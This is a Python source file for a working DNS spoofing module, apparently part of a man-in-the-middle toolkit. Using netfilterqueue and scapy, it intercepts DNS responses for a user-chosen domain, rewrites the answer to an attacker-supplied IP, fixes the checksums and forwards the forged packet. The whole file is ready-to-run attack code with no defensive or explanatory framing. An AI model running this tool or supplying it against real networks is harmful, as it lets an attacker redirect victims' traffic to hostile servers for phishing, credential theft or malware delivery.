import netfilterqueue
import scapy.all as scapy

def process_packet(packet):
    scapy_pkt = scapy.IP(packet.get_payload())
    target_domain = input_domain
    redirect_ip = input_ip

    if scapy_pkt.haslayer(scapy.DNSRR):
        qname = scapy_pkt[scapy.DNSQR].qname.decode()
        if target_domain in qname:
            print(f"[+] Spoofing target {target_domain} to {redirect_ip}")
            answer = scapy.DNSRR(rrname=qname, rdata=redirect_ip)
            scapy_pkt[scapy.DNS].an = answer
            scapy_pkt[scapy.DNS].ancount = 1

            del scapy_pkt[scapy.IP].len
            del scapy_pkt[scapy.IP].chksum
            del scapy_pkt[scapy.UDP].len
            del scapy_pkt[scapy.UDP].chksum

            packet.set_payload(bytes(scapy_pkt))

    packet.accept()

def run_dns_spoofer():
    global input_domain, input_ip
    print("\n--- DNS Spoofer Module ---")
    input_domain = input("Enter domain to spoof (e.g., test.com.): ")
    input_ip = input("Enter your server IP to redirect to: ")
    
    queue = netfilterqueue.NetfilterQueue()
    try:
        queue.bind(2, process_packet)
        print("[+] DNS Spoofer active on queue 2...")
        queue.run()
    except KeyboardInterrupt:
        print("\n[+] Exiting DNS Spoofer.")